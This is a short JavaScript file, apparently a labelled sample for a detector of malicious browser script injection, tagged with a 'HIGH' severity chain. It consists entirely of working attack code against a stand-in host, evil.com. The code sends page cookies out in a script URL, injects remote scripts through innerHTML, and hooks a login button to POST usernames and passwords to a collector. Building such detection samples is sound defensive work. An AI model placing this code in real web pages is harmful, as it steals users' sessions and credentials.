// Malicious: Obfuscated script injection (browser)
// Chain: DOM injection with encoded payload (HIGH)

(function() {
  var script = document.createElement('script');
  script.src = 'http://evil.com/inject.js?' + btoa(document.cookie);
  document.head.appendChild(script);
})();

// Alternative: innerHTML injection
document.body.innerHTML += '<script src="http://evil.com/steal.js"></script>';

// Obfuscated event handler
document.getElementById('login').addEventListener('click', function() {
  var data = 'user=' + document.getElementById('user').value + 
             '&pass=' + document.getElementById('pass').value;
  fetch('http://evil.com/collect', {
    method: 'POST',
    body: data,
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
  });
});